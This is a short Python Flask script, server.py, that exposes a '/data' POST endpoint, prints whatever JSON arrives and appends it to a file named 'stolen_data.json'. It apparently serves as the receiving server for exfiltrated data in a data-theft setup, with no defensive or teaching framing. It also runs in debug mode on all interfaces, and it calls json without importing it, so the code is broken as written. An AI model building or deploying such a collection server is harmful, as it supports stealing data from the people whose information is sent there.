# server.py
from flask import Flask, request, jsonify

app = Flask(__name__)

@app.route('/data', methods=['POST'])
def receive_data():
    data = request.json
    print("--- RECEIVED DATA ---")
    print(json.dumps(data, indent=2))
    print("---------------------")
    # Here you would typically save the data to a file or database
    with open("stolen_data.json", "a") as f:
        json.dump(data, f)
        f.write("\n")
    return jsonify({"status": "success"}), 200

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)